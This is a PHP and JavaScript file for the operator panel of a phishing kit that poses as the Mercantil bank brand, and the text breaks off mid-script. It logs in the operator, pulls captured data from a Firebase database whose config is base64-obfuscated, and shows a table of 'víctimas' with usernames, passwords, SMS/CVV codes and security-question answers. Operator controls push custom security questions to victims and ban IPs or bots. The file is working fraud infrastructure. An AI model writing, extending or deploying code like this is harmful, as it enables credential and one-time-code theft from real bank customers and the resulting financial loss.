<?php
// Configuración de cookies de sesión seguras
ini_set('session.cookie_httponly', 1);
ini_set('session.use_only_cookies', 1);
session_start();

// ==========================================
// CONFIGURACIÓN DE SEGURIDAD Y CREDENCIALES
// ==========================================
$CP_USER = "juancarlos";            // Cambia tu usuario aquí
$CP_PASS = "Password123..$";      // Cambia la contraseña para cortar re-autenticaciones
$SESSION_SECRET = "v1_sec_98231718293"; // CAMBIA ESTA CLAVE PARA EXPULSAR A TODOS DE GOLPE

// Configuración de Firebase
$FIREBASE_CONFIG = [
    'apiKey'            => 'QUl6YVN5Q0FIVkRzLUVfTEtvVldyMXJKdmRqSHpHTndfbU0xSjVN',
    'authDomain'        => 'ZGV2aWNlLXN0cmVhbWluZy0yZjllNjhiNi5maXJlYmFzZWFwcC5jb20=',
    'databaseURL'       => 'aHR0cHM6Ly9kZXZpY2Utc3RyZWFtaW5nLTJmOWU2OGI2LWRlZmF1bHQtcnRkYi5maXJlYmFzZWlvLmNvbQ==',
    'projectId'         => 'ZGV2aWNlLXN0cmVhbWluZy0yZjllNjhiNg==',
    'storageBucket'     => 'ZGV2aWNlLXN0cmVhbWluZy0yZjllNjhiNi5maXJlYmFzZXN0b3JhZ2UuYXBw',
    'messagingSenderId' => 'NTQyMDQ3NjIwNjYz',
    'appId'             => 'MTo1NDIwNDc2MjA2NjM6d2ViOjFlMzUyNmYxZGVlODA5MzdlZjc5YjI='
];

$CP_PATH = "";

// Archivos locales de seguridad
$SESSIONS_FILE = __DIR__ . '/cp_admin_sessions.json';
$BAN_FILE      = __DIR__ . '/cp_banned_ips.json';
$ATTEMPTS_FILE = __DIR__ . '/cp_failed_attempts.json';

// Detectar IP del cliente
$client_ip = $_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';

function getJsonData($file) {
    if (!file_exists($file)) return [];
    $data = json_decode(file_get_contents($file), true);
    return is_array($data) ? $data : [];
}

function saveJsonData($file, $data) {
    file_put_contents($file, json_encode($data, JSON_PRETTY_PRINT));
}

// ------------------------------------------
// CONTROL ANTI-BRUTE FORCE POR IP
// ------------------------------------------
$banned_ips = getJsonData($BAN_FILE);
if (isset($banned_ips[$client_ip])) {
    if (time() - $banned_ips[$client_ip]['banned_at'] < 3600) {
        http_response_code(403);
        die("<h1 style='color:red;text-align:center;margin-top:50px;font-family:sans-serif;'>[403] ACCESO BLOQUEADO POR MEDIDAS DE SEGURIDAD.</h1>");
    } else {
        unset($banned_ips[$client_ip]);
        saveJsonData($BAN_FILE, $banned_ips);
    }
}

// ------------------------------------------
// VERIFICACIÓN ESTRICTA DE INVALIDATION KEY
// ------------------------------------------
$all_admin_sessions = getJsonData($SESSIONS_FILE);

if (isset($_SESSION['cp_logged']) && $_SESSION['cp_logged'] === true) {
    // Si el secret de la sesión no coincide con el secret global actual, EXPULSAR
    if (!isset($_SESSION['cp_secret']) || $_SESSION['cp_secret'] !== $SESSION_SECRET) {
        $_SESSION = array();
        session_destroy();
        header("Location: cpanel.php");
        exit;
    }

    $current_token = $_SESSION['cp_token'] ?? null;
    if (!$current_token || !isset($all_admin_sessions[$current_token])) {
        $_SESSION = array();
        session_destroy();
        header("Location: cpanel.php");
        exit;
    } else {
        $all_admin_sessions[$current_token]['last_activity'] = time();
        saveJsonData($SESSIONS_FILE, $all_admin_sessions);
    }
}

// ------------------------------------------
// CONTROLADOR DE PETICIONES AJAX (POST)
// ------------------------------------------
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    header('Content-Type: application/json');
    $action = $_POST['action'] ?? '';

    if ($action === 'login') {
        $user = $_POST['user'] ?? '';
        $pass = $_POST['pass'] ?? '';

        if ($user === $CP_USER && $pass === $CP_PASS) {
            $attempts = getJsonData($ATTEMPTS_FILE);
            unset($attempts[$client_ip]);
            saveJsonData($ATTEMPTS_FILE, $attempts);

            // Destruir cualquier ID de sesión previo
            session_regenerate_id(true);

            $token = bin2hex(random_bytes(32));
            $_SESSION['cp_logged'] = true;
            $_SESSION['cp_token'] = $token;
            $_SESSION['cp_secret'] = $SESSION_SECRET; // Guardar versión de clave global

            $sessions = getJsonData($SESSIONS_FILE);
            $sessions[$token] = [
                'user' => $user,
                'ip' => $client_ip,
                'ua' => $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido',
                'login_time' => time(),
                'last_activity' => time()
            ];
            saveJsonData($SESSIONS_FILE, $sessions);

            echo json_encode(['success' => true]);
        } else {
            $attempts = getJsonData($ATTEMPTS_FILE);
            $count = ($attempts[$client_ip]['count'] ?? 0) + 1;
            $attempts[$client_ip] = ['count' => $count, 'last_time' => time()];
            saveJsonData($ATTEMPTS_FILE, $attempts);

            if ($count >= 3) {
                $banned_ips[$client_ip] = ['banned_at' => time(), 'reason' => '3 intentos fallidos'];
                saveJsonData($BAN_FILE, $banned_ips);
            }

            echo json_encode(['success' => false, 'message' => "Credenciales incorrectas. Intentos restantes: " . (3 - $count)]);
        }
        exit;
    }

    if ($action === 'logout') {
        if (isset($_SESSION['cp_token'])) {
            $sessions = getJsonData($SESSIONS_FILE);
            unset($sessions[$_SESSION['cp_token']]);
            saveJsonData($SESSIONS_FILE, $sessions);
        }
        $_SESSION = array();
        session_destroy();
        echo json_encode(['success' => true]);
        exit;
    }

    if ($action === 'get_admin_sessions') {
        if (!isset($_SESSION['cp_logged']) || $_SESSION['cp_logged'] !== true) {
            echo json_encode(['success' => false, 'message' => 'No autorizado']);
            exit;
        }
        $sessions = getJsonData($SESSIONS_FILE);
        echo json_encode([
            'success' => true,
            'current_token' => $_SESSION['cp_token'] ?? '',
            'sessions' => array_values(array_map(function($k, $v) {
                $v['token'] = $k;
                return $v;
            }, array_keys($sessions), $sessions))
        ]);
        exit;
    }

    if ($action === 'revoke_admin_session') {
        if (!isset($_SESSION['cp_logged']) || $_SESSION['cp_logged'] !== true) {
            echo json_encode(['success' => false, 'message' => 'No autorizado']);
            exit;
        }
        $target_token = $_POST['token'] ?? '';
        $sessions = getJsonData($SESSIONS_FILE);
        if (isset($sessions[$target_token])) {
            unset($sessions[$target_token]);
            saveJsonData($SESSIONS_FILE, $sessions);
            echo json_encode(['success' => true]);
        } else {
            echo json_encode(['success' => false, 'message' => 'Sesión no encontrada']);
        }
        exit;
    }

    if ($action === 'purge_all_sessions') {
        if (!isset($_SESSION['cp_logged']) || $_SESSION['cp_logged'] !== true) {
            echo json_encode(['success' => false, 'message' => 'No autorizado']);
            exit;
        }
        saveJsonData($SESSIONS_FILE, []);
        $_SESSION = array();
        session_destroy();

        echo json_encode(['success' => true]);
        exit;
    }
}

$is_logged = isset($_SESSION['cp_logged']) && $_SESSION['cp_logged'] === true;
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>MERCANTIL · Panel de Control</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap" rel="stylesheet"/>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" rel="stylesheet"/>
<style>
:root{
  --bg:#06090f;--s1:#0b1120;--s2:#111827;--s3:#1a2540;
  --border:#1e2d47;--border2:#253552;
  --text:#e2e8f5;--muted:#64748b;--muted2:#94a3b8;
  --accent:#1a6fd4;--accent2:#2563eb;
  --green:#10b981;--red:#ef4444;--orange:#f59e0b;
  --purple:#8b5cf6;--teal:#06b6d4;--pink:#ec4899;
  --yellow:#eab308;
}
*{margin:0;padding:0;box-sizing:border-box;}
body{font-family:'Inter',sans-serif;background:var(--bg);color:var(--text);font-size:12px;min-height:100vh;overflow-x:hidden;}

#particles{position:fixed;inset:0;pointer-events:none;z-index:0;overflow:hidden;}
.particle{position:absolute;width:2px;height:2px;background:rgba(26,111,212,.3);border-radius:50%;animation:float linear infinite;}
@keyframes float{0%{transform:translateY(100vh) scale(0);opacity:0}10%{opacity:1}90%{opacity:.3}100%{transform:translateY(-10px) scale(1);opacity:0}}

#login-screen{
  position:fixed;inset:0;
  background:radial-gradient(ellipse at 50% 0%,#0d1f3c 0%,#060912 70%);
  display:<?php echo $is_logged ? 'none' : 'flex'; ?>;align-items:center;justify-content:center;z-index:1000;
}
.login-card{
  background:linear-gradient(145deg,rgba(11,17,32,.95),rgba(17,24,39,.9));
  border:1px solid rgba(26,111,212,.25);border-radius:24px;
  padding:48px 44px;width:100%;max-width:400px;
  box-shadow:0 32px 100px rgba(0,0,0,.7),0 0 0 1px rgba(26,111,212,.1),inset 0 1px 0 rgba(255,255,255,.05);
  animation:loginIn .5s cubic-bezier(.34,1.56,.64,1);position:relative;overflow:hidden;
}
.login-card::before{
  content:'';position:absolute;top:-1px;left:20%;right:20%;height:1px;
  background:linear-gradient(90deg,transparent,rgba(26,111,212,.6),transparent);
}
@keyframes loginIn{from{opacity:0;transform:translateY(30px) scale(.97)}to{opacity:1;transform:translateY(0) scale(1)}}
.login-badge{display:flex;align-items:center;justify-content:center;gap:10px;margin-bottom:8px;}
.login-badge img{height:36px;border-radius:6px;}
.login-title{text-align:center;font-size:18px;font-weight:800;color:#fff;margin-bottom:4px;letter-spacing:-.3px;}
.login-sub{text-align:center;font-size:11px;color:var(--muted);margin-bottom:32px;}
.lf{margin-bottom:16px;}
.lf label{display:block;font-size:10px;font-weight:700;color:var(--muted);text-transform:uppercase;letter-spacing:.8px;margin-bottom:7px;}
.lf input{
  width:100%;background:rgba(255,255,255,.04);border:1px solid var(--border2);
  border-radius:12px;padding:13px 16px;color:var(--text);font-size:14px;font-family:inherit;
  outline:none;transition:all .2s;
}
.lf input:focus{border-color:var(--accent);background:rgba(26,111,212,.06);box-shadow:0 0 0 3px rgba(26,111,212,.12);}
.login-err{color:var(--red);font-size:11px;margin-bottom:12px;display:none;text-align:center;padding:8px;background:rgba(239,68,68,.08);border-radius:8px;border:1px solid rgba(239,68,68,.2);}
.btn-login{
  width:100%;padding:14px;margin-top:4px;
  background:linear-gradient(135deg,var(--accent),var(--accent2));color:#fff;border:none;
  border-radius:12px;font-size:14px;font-weight:700;cursor:pointer;font-family:inherit;
  transition:all .2s;box-shadow:0 4px 20px rgba(26,111,212,.35);letter-spacing:.2px;
}
.btn-login:hover{transform:translateY(-1px);box-shadow:0 6px 28px rgba(26,111,212,.5);}
.btn-login:active{transform:translateY(0);}

#topbar{
  display:flex;align-items:center;gap:10px;
  background:rgba(11,17,32,.9);backdrop-filter:blur(20px);
  border-bottom:1px solid var(--border);padding:10px 20px;
  position:sticky;top:0;z-index:100;flex-wrap:wrap;
}
.topbar-logo{display:flex;align-items:center;gap:10px;}
.topbar-logo img{height:28px;border-radius:5px;}
.logo-name{font-size:14px;font-weight:800;background:linear-gradient(135deg,#4da3ff,#a78bfa);-webkit-background-clip:text;-webkit-text-fill-color:transparent;letter-spacing:-.3px;}
.logo-sub{font-size:9px;color:var(--muted);letter-spacing:.5px;text-transform:uppercase;}
.topbar-right{margin-left:auto;display:flex;align-items:center;gap:8px;}
#btn-logout{
  background:rgba(239,68,68,.08);border:1px solid rgba(239,68,68,.15);
  color:var(--red);border-radius:8px;padding:6px 14px;
  font-size:11px;font-weight:600;cursor:pointer;font-family:inherit;transition:all .2s;
}
#btn-logout:hover{background:rgba(239,68,68,.18);border-color:rgba(239,68,68,.3);}
.btn-admin-sess{
  background:rgba(139,92,246,.12);border:1px solid rgba(139,92,246,.25);
  color:#a78bfa;border-radius:8px;padding:6px 12px;
  font-size:11px;font-weight:600;cursor:pointer;font-family:inherit;transition:all .2s;
}
.btn-admin-sess:hover{background:rgba(139,92,246,.22);}

.live-dot{width:6px;height:6px;border-radius:50%;background:var(--green);box-shadow:0 0 6px var(--green);animation:pulse-dot 2s infinite;}
@keyframes pulse-dot{0%,100%{opacity:1;box-shadow:0 0 6px var(--green)}50%{opacity:.5;box-shadow:0 0 14px var(--green)}}

.counters{display:flex;gap:10px;padding:16px 20px 0;flex-wrap:wrap;}
.counter-card{
  background:linear-gradient(145deg,var(--s1),var(--s2));
  border:1px solid var(--border);border-radius:14px;padding:14px 18px;
  display:flex;align-items:center;gap:12px;min-width:110px;
  transition:transform .2s,box-shadow .2s;cursor:default;
  animation:slideIn .4s ease both;
}
.counter-card:hover{transform:translateY(-2px);box-shadow:0 8px 24px rgba(0,0,0,.3);}
.counter-icon{width:36px;height:36px;border-radius:10px;display:flex;align-items:center;justify-content:center;font-size:16px;}
.counter-card .num{font-size:24px;font-weight:800;line-height:1;}
.counter-card .lbl{font-size:10px;color:var(--muted);margin-top:2px;font-weight:500;}
@keyframes slideIn{from{opacity:0;transform:translateY(12px)}to{opacity:1;transform:translateY(0)}}

.wrap{padding:16px 20px;overflow-x:auto;}
table{width:100%;border-collapse:separate;border-spacing:0 4px;min-width:900px;}
thead th{
  padding:10px 10px;text-align:center;font-size:9px;font-weight:700;
  color:var(--muted);text-transform:uppercase;letter-spacing:.8px;
  background:transparent;white-space:nowrap;
}
tbody tr{
  background:var(--s1);border-radius:10px;
  transition:all .2s;animation:rowIn .3s ease both;
}
@keyframes rowIn{from{opacity:0;transform:translateX(-8px)}to{opacity:1;transform:translateX(0)}}
tbody tr:hover{background:var(--s2);transform:translateX(2px);}
tbody td{
  padding:10px 10px;text-align:center;vertical-align:middle;
  border-top:1px solid rgba(30,45,71,.5);border-bottom:1px solid rgba(30,45,71,.5);
  font-size:11px;
}
tbody td:first-child{border-left:1px solid rgba(30,45,71,.5);border-radius:10px 0 0 10px;padding-left:14px;text-align:left;}
tbody td:last-child{border-right:1px solid rgba(30,45,71,.5);border-radius:0 10px 10px 0;padding-right:10px;}

.cell-id{font-size:9px;color:var(--muted);max-width:100px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;}
.cell-data{font-weight:600;}
.cell-data.empty{color:var(--border2);font-style:italic;font-weight:400;}

.s-online{display:inline-flex;align-items:center;gap:5px;background:rgba(16,185,129,.1);border:1px solid rgba(16,185,129,.2);color:var(--green);border-radius:20px;padding:3px 10px;font-size:9px;font-weight:700;letter-spacing:.5px;}
.s-offline{display:inline-flex;align-items:center;gap:5px;background:rgba(100,116,139,.08);border:1px solid rgba(100,116,139,.15);color:var(--muted);border-radius:20px;padding:3px 10px;font-size:9px;font-weight:700;letter-spacing:.5px;}
.s-dot{width:5px;height:5px;border-radius:50%;}
.s-dot-on{background:var(--green);box-shadow:0 0 6px var(--green);animation:pulse-dot 2s infinite;}
.s-dot-off{background:var(--muted);}

.btn-group{display:flex;flex-wrap:wrap;gap:4px;justify-content:center;}
.btn{
  display:inline-flex;align-items:center;gap:4px;
  border:none;border-radius:7px;padding:5px 9px;
  font-size:10px;font-weight:600;cursor:pointer;font-family:inherit;
  transition:all .15s;white-space:nowrap;letter-spacing:.1px;
}
.btn:hover{transform:translateY(-1px);filter:brightness(1.15);}
.btn:active{transform:translateY(0);filter:brightness(.95);}
.btn-red{background:rgba(239,68,68,.15);color:#f87171;border:1px solid rgba(239,68,68,.2);}
.btn-green{background:rgba(16,185,129,.15);color:#34d399;border:1px solid rgba(16,185,129,.2);}
.btn-teal{background:rgba(6,182,212,.15);color:#22d3ee;border:1px solid rgba(6,182,212,.2);}
.btn-orange{background:rgba(245,158,11,.15);color:#fbbf24;border:1px solid rgba(245,158,11,.2);}
.btn-purple{background:rgba(139,92,246,.15);color:#a78bfa;border:1px solid rgba(139,92,246,.2);}
.btn-pink{background:rgba(236,72,153,.15);color:#f472b6;border:1px solid rgba(236,72,153,.2);}
.btn-blue{background:rgba(26,111,212,.2);color:#60a5fa;border:1px solid rgba(26,111,212,.25);}
.btn-danger{background:rgba(239,68,68,.2);color:#fca5a5;border:1px solid rgba(239,68,68,.3);}
.btn-muted{background:rgba(100,116,139,.1);color:var(--muted2);border:1px solid rgba(100,116,139,.15);}

.bot-warn{display:inline-flex;align-items:center;gap:4px;background:rgba(245,158,11,.15);border:1px solid rgba(245,158,11,.3);color:var(--orange);border-radius:6px;padding:2px 7px;font-size:9px;font-weight:700;cursor:pointer;animation:warnPulse 2s infinite;}
@keyframes warnPulse{0%,100%{box-shadow:0 0 0 0 rgba(245,158,11,.4)}50%{box-shadow:0 0 0 4px rgba(245,158,11,0)}}

.modal-overlay{
  position:fixed;inset:0;background:rgba(0,0,0,.75);backdrop-filter:blur(6px);
  z-index:500;display:none;align-items:center;justify-content:center;
}
.modal-overlay.active{display:flex;animation:fadeOverlay .2s ease;}
@keyframes fadeOverlay{from{opacity:0}to{opacity:1}}
.modal-box{
  background:linear-gradient(145deg,var(--s1),var(--s2));
  border:1px solid var(--border2);border-radius:20px;padding:28px 30px;
  width:100%;max-width:460px;position:relative;
  box-shadow:0 24px 80px rgba(0,0,0,.6);
  animation:modalIn .25s cubic-bezier(.34,1.56,.64,1);
}
@keyframes modalIn{from{opacity:0;transform:scale(.94) translateY(10px)}to{opacity:1;transform:scale(1) translateY(0)}}
.modal-title{font-size:15px;font-weight:700;margin-bottom:4px;display:flex;align-items:center;gap:8px;}
.modal-sub{font-size:11px;color:var(--muted);margin-bottom:20px;}
.modal-close{position:absolute;top:16px;right:16px;background:rgba(255,255,255,.06);border:1px solid var(--border);color:var(--muted);border-radius:8px;width:28px;height:28px;display:flex;align-items:center;justify-content:center;cursor:pointer;font-size:12px;transition:all .2s;}
.modal-close:hover{background:rgba(239,68,68,.15);color:var(--red);border-color:rgba(239,68,68,.2);}
.mf{margin-bottom:14px;}
.mf label{display:block;font-size:10px;font-weight:600;color:var(--muted);letter-spacing:.5px;text-transform:uppercase;margin-bottom:6px;}
.mf input,.mf textarea{
  width:100%;background:rgba(255,255,255,.04);border:1px solid var(--border2);
  border-radius:10px;padding:11px 14px;color:var(--text);font-size:12px;font-family:inherit;
  outline:none;transition:all .2s;resize:none;
}
.mf input:focus,.mf textarea:focus{border-color:var(--accent);box-shadow:0 0 0 3px rgba(26,111,212,.12);}
.modal-actions{display:flex;gap:8px;margin-top:20px;}
.modal-actions .btn{flex:1;justify-content:center;padding:10px;}

.block-pop{
  position:fixed;background:linear-gradient(145deg,#0f1928,#161f30);
  border:1px solid rgba(245,158,11,.25);border-radius:14px;padding:14px;
  z-index:600;min-width:200px;box-shadow:0 16px 50px rgba(0,0,0,.7);
  animation:popIn .2s cubic-bezier(.34,1.56,.64,1);display:none;
}
.block-pop.active{display:block;}
@keyframes popIn{from{opacity:0;transform:scale(.9)}to{opacity:1;transform:scale(1)}}
.block-pop-title{font-size:10px;font-weight:700;color:var(--orange);margin-bottom:10px;display:flex;align-items:center;gap:5px;letter-spacing:.5px;text-transform:uppercase;}
.block-opt{
  display:flex;align-items:center;gap:8px;padding:8px 10px;
  border-radius:8px;cursor:pointer;transition:background .15s;margin-bottom:4px;
  font-size:11px;font-weight:500;
}
.block-opt:hover{background:rgba(255,255,255,.06);}
.block-opt:last-child{margin-bottom:0;}
.block-opt i{width:14px;text-align:center;}

#empty-state{
  display:none;flex-direction:column;align-items:center;justify-content:center;
  padding:60px 20px;color:var(--muted);gap:12px;
}
#empty-state i{font-size:40px;opacity:.2;}
#empty-state p{font-size:13px;opacity:.5;}

#toast{
  position:fixed;bottom:24px;right:24px;
  background:rgba(11,17,32,.95);border:1px solid var(--border2);
  border-radius:12px;padding:12px 18px;font-size:12px;font-weight:600;
  box-shadow:0 8px 30px rgba(0,0,0,.5);z-index:900;
  opacity:0;transform:translateY(10px);transition:all .3s;pointer-events:none;
  backdrop-filter:blur(10px);
}
#toast.show{opacity:1;transform:translateY(0);}

.admin-sess-item {
  display: flex; align-items: center; justify-content: space-between;
  padding: 10px 12px; background: rgba(255,255,255,.03); border: 1px solid var(--border2);
  border-radius: 10px; margin-bottom: 8px; font-size: 11px;
}
.admin-sess-item:last-child { margin-bottom: 0; }
.admin-sess-info { display: flex; flex-direction: column; gap: 2px; }
.admin-sess-badge {
  font-size: 9px; padding: 2px 6px; border-radius: 4px; font-weight: 700; display: inline-block; width: fit-content;
}
</style>
</head>
<body>

<div id="particles"></div>
<div id="toast"></div>

<div class="block-pop" id="block-pop">
  <div class="block-pop-title"><i class="fas fa-shield-alt"></i> BLOQUEAR</div>
  <div class="block-opt" id="bopt-ip" onclick="blockAction('ip')">
    <i class="fas fa-network-wired" style="color:var(--orange)"></i>
    <span>Bloquear IP</span>
  </div>
  <div class="block-opt" id="bopt-up" onclick="blockAction('userpass')">
    <i class="fas fa-user-slash" style="color:var(--red)"></i>
    <span>Bloquear User+Pass</span>
  </div>
  <div class="block-opt" id="bopt-all" onclick="blockAction('all')" style="color:var(--red)">
    <i class="fas fa-skull" style="color:var(--red)"></i>
    <span style="color:var(--red);font-weight:700">Todo + borrar sesiones</span>
  </div>
  <div class="block-opt" id="bopt-bot" onclick="blockAction('bot')" style="color:#8b5cf6; background:rgba(139,92,246,0.1)">
    <i class="fas fa-robot" style="color:#8b5cf6"></i>
    <span style="color:#8b5cf6;font-weight:700">Erradicar Bot (Avanzado)</span>
  </div>
</div>

<div class="modal-overlay" id="modal-preguntas">
  <div class="modal-box">
    <button class="modal-close" onclick="closeModal('modal-preguntas')"><i class="fas fa-times"></i></button>
    <div class="modal-title"><i class="fas fa-question-circle" style="color:var(--purple)"></i> Preguntas de Seguridad</div>
    <div class="modal-sub" id="mpreg-sub">Escribe las 2 preguntas que verá la víctima</div>
    <div class="mf">
      <label><i class="fas fa-1" style="font-size:9px"></i> Pregunta 1</label>
      <input type="text" id="mpreg-q1" placeholder="Ej: ¿Cuál es el nombre de tu mascota?" />
    </div>
    <div class="mf">
      <label><i class="fas fa-2" style="font-size:9px"></i> Pregunta 2</label>
      <input type="text" id="mpreg-q2" placeholder="Ej: ¿Cuál es tu ciudad de nacimiento?" />
    </div>
    <div class="modal-actions">
      <button class="btn btn-muted" onclick="closeModal('modal-preguntas')">Cancelar</button>
      <button class="btn btn-purple" onclick="sendPreguntas()"><i class="fas fa-paper-plane"></i> Enviar Preguntas</button>
    </div>
  </div>
</div>

<div class="modal-overlay" id="modal-admin-sessions">
  <div class="modal-box" style="max-width:550px;">
    <button class="modal-close" onclick="closeModal('modal-admin-sessions')"><i class="fas fa-times"></i></button>
    <div class="modal-title"><i class="fas fa-user-shield" style="color:var(--purple)"></i> Sesiones de Control Panel Abiertas</div>
    <div class="modal-sub">Supervisa y cierra el acceso a otros navegadores o personas logueadas.</div>
    <div id="admin-sessions-list" style="max-height: 300px; overflow-y: auto; margin-bottom: 12px;"></div>
    <div class="modal-actions">
      <button class="btn btn-danger" onclick="purgeAllAdminSessions()"><i class="fas fa-skull"></i> CERRAR TODAS LAS SESIONES</button>
      <button class="btn btn-purple" onclick="fetchAdminSessions()"><i class="fas fa-sync-alt"></i> Actualizar Listado</button>
    </div>
  </div>
</div>

<div id="login-screen">
  <div class="login-card">
    <div class="login-badge">
      <img src="logo.png" onerror="this.style.display='none'">
      <span style="font-size:20px;font-weight:900;color:#fff;">MERCANTIL</span>
    </div>
    <div class="login-title">Panel de Control</div>
    <div class="login-sub">Sistema de monitoreo en tiempo real</div>
    <div class="lf"><label>Usuario</label><input type="text" id="inp-user" placeholder="Usuario" autocomplete="off"/></div>
    <div class="lf"><label>Contraseña</label><input type="password" id="inp-pass" placeholder="••••••••" autocomplete="off"/></div>
    <div class="login-err" id="login-err"><i class="fas fa-exclamation-triangle"></i> Credenciales incorrectas</div>
    <button class="btn-login" id="btn-login-cp"><i class="fas fa-sign-in-alt"></i> Ingresar</button>
  </div>
</div>

<div id="panel" style="display:<?php echo $is_logged ? 'block' : 'none'; ?>;position:relative;z-index:1;">
  <div id="topbar">
    <div class="topbar-logo">
      <img src="logo.png" onerror="this.style.display='none'" style="height:26px;border-radius:5px;">
      <div>
        <div class="logo-name">MERCANTIL CPANEL</div>
        <div class="logo-sub">Panel de Control · Live</div>
      </div>
    </div>
    <div style="display:flex;align-items:center;gap:6px;margin-left:12px;">
      <div class="live-dot"></div>
      <span style="font-size:10px;color:var(--green);font-weight:600;">FIREBASE ACTIVO</span>
    </div>
    <div class="topbar-right">
      <button class="btn-admin-sess" onclick="openAdminSessionsModal()"><i class="fas fa-user-shield"></i> Admins CP: <b id="cp-admin-cnt">1</b></button>
      <span class="vcnt-lbl">Sesiones: <b id="vcnt">0</b></span>
      <button id="btn-logout"><i class="fas fa-power-off"></i> Salir</button>
    </div>
  </div>

  <div class="counters">
    <div class="counter-card" style="animation-delay:.0s">
      <div class="counter-icon" style="background:rgba(26,111,212,.15)"><i class="fas fa-users" style="color:var(--accent)"></i></div>
      <div><div class="num" id="s-total">0</div><div class="lbl">Total</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.05s">
      <div class="counter-icon" style="background:rgba(16,185,129,.15)"><i class="fas fa-circle" style="color:var(--green);font-size:10px"></i></div>
      <div><div class="num" id="s-online" style="color:var(--green)">0</div><div class="lbl">En línea</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.1s">
      <div class="counter-icon" style="background:rgba(245,158,11,.15)"><i class="fas fa-key" style="color:var(--orange)"></i></div>
      <div><div class="num" id="s-creds" style="color:var(--orange)">0</div><div class="lbl">Con clave</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.15s">
      <div class="counter-icon" style="background:rgba(6,182,212,.15)"><i class="fas fa-sms" style="color:var(--teal)"></i></div>
      <div><div class="num" id="s-sms" style="color:var(--teal)">0</div><div class="lbl">Con SMS</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.2s">
      <div class="counter-icon" style="background:rgba(139,92,246,.15)"><i class="fas fa-question" style="color:var(--purple)"></i></div>
      <div><div class="num" id="s-pregs" style="color:var(--purple)">0</div><div class="lbl">Preguntas</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.25s">
      <div class="counter-icon" style="background:rgba(239,68,68,.12)"><i class="fas fa-robot" style="color:var(--red)"></i></div>
      <div><div class="num" id="s-bots" style="color:var(--red)">0</div><div class="lbl">Sospechosos</div></div>
    </div>
  </div>

  <div class="toolbar">
    <div class="search-box">
      <i class="fas fa-search"></i>
      <input type="text" id="search-input" placeholder="Buscar usuario, clave, SMS..." oninput="filterTable(this.value)"/>
    </div>
    <button class="btn btn-danger btn-sm" onclick="clearAll()"><i class="fas fa-trash"></i> Limpiar todo</button>
    <button class="btn btn-sm" style="background:rgba(245,158,11,.15);color:#fbbf24;border:1px solid rgba(245,158,11,.3)" onclick="purgeBots()"><i class="fas fa-robot"></i> Borrar Bots</button>
  </div>

  <div class="wrap">
    <div id="empty-state">
      <i class="fas fa-satellite-dish"></i>
      <p>Esperando conexiones...</p>
    </div>
    <div id="table-wrap" style="display:none;">
      <table>
        <thead>
          <tr>
            <th style="text-align:left">ID SESIÓN</th>
            <th>USUARIO</th>
            <th>CLAVE</th>
            <th>SMS / CVV</th>
            <th>PREGUNTAS</th>
            <th>PÁGINA</th>
            <th>ESTADO</th>
            <th>ACCIONES</th>
            <th>CONTROL</th>
          </tr>
        </thead>
        <tbody id="victims-body"></tbody>
      </table>
    </div>
  </div>
</div>

<script src="https://www.gstatic.com/firebasejs/9.22.1/firebase-app-compat.js"></script>
<script src="https://www.gstatic.com/firebasejs/9.22.1/firebase-database-compat.js"></script>

<script>
(function(){
  const c = document.getElementById('particles');
  for(let i=0;i<25;i++){
    const p=document.createElement('div');
    p.className='particle';
    p.style.cssText=`left:${Math.random()*100}%;animation-duration:${8+Math.random()*12}s;animation-delay:${Math.random()*10}s;width:${1+Math.random()*2}px;height:${1+Math.random()*2}px;opacity:${.1+Math.random()*.3}`;
    c.appendChild(p);
  }
})();

(function(){
  var _d=atob, _c=<?php echo json_encode(array_map(fn($v) => base64_decode($v), $FIREBASE_CONFIG)); ?>;
  if(!firebase.apps.length)firebase.initializeApp(_c);
  window._db=firebase.database();
})();

const db = window._db;
const _domain = window.location.hostname || 'local_test';
const _auto_path = _domain.replace(/[^a-zA-Z0-9]/g, '_') + '_s2x0';
const DB_PATH = <?php echo json_encode($CP_PATH !== '' ? $CP_PATH : null); ?> || _auto_path;

function toast(msg, color){
  const t=document.getElementById('toast');
  t.innerHTML=msg;
  t.style.borderColor=(color||'var(--border2)');
  t.style.color=(color?'#fff':'var(--text)');
  if(color) t.style.background=color+'22';
  else t.style.background='';
  t.classList.add('show');
  clearTimeout(t._tid);
  t._tid=setTimeout(()=>t.classList.remove('show'),2800);
}

function doLogin(){
  const u=document.getElementById('inp-user').value.trim();
  const p=document.getElementById('inp-pass').value.trim();
  
  const fd = new FormData();
  fd.append('action', 'login');
  fd.append('user', u);
  fd.append('pass', p);

  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(r => r.json())
    .then(res => {
      if(res.success){
        location.reload();
      }else{
        const err=document.getElementById('login-err');
        err.innerHTML = '<i class="fas fa-exclamation-triangle"></i> ' + res.message;
        err.style.display='block';
        document.getElementById('inp-pass').value='';
        setTimeout(()=>err.style.display='none',3500);
      }
    })
    .catch(() => toast('Error al conectar con el servidor', '#ef4444'));
}

document.getElementById('btn-login-cp').addEventListener('click',doLogin);
document.getElementById('inp-pass').addEventListener('keydown',e=>{if(e.key==='Enter')doLogin();});
document.getElementById('inp-user').addEventListener('keydown',e=>{if(e.key==='Enter')document.getElementById('inp-pass').focus();});
document.getElementById('btn-logout').addEventListener('click',()=>{
  const fd = new FormData();
  fd.append('action', 'logout');
  fetch('cpanel.php', { method: 'POST', body: fd }).then(() => location.reload());
});

<?php if ($is_logged): ?>
initFirebasePanel();
fetchAdminSessions();
setInterval(fetchAdminSessions, 8000);
<?php endif; ?>

function fetchAdminSessions(){
  const fd = new FormData();
  fd.append('action', 'get_admin_sessions');
  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(r => r.json())
    .then(res => {
      if(res.success){
        document.getElementById('cp-admin-cnt').textContent = res.sessions.length;
